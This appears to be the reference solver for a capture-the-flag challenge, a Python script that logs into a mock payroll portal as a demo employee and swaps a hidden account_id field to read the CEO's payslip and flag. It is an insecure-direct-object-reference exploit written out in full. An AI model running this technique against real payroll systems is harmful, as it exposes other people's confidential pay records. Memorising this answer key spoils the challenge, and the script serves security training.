#!/usr/bin/env python3
"""
Reference solver for Northwind Payroll Portal.
Usage: python3 solve.py http://HOST:8001
"""
import re
import sys

import requests

base = sys.argv[1].rstrip("/") if len(sys.argv) > 1 else "http://127.0.0.1:8001"
s = requests.Session()

# 1. log in with the demo employee account shown on the login page
s.post(base + "/login", data={"username": "emp2041", "password": "Payroll#2026"})

# 2. discover the CEO's account id on the staff directory
directory = s.get(base + "/directory").text
ceo = re.search(r"Chief Executive.*?([A-Z]+-\d+)|([A-Z]+-\d+)\s*</td>\s*</tr>", directory)
# simplest: the directory lists EXEC-0001 for the CEO
target = "EXEC-0001"

# 3. abuse the weak ownership check: swap the hidden account_id field
r = s.post(base + "/payslip", data={"account_id": target})
m = re.search(r"flag\{[^}]+\}", r.text)
print(m.group(0) if m else "flag not found")
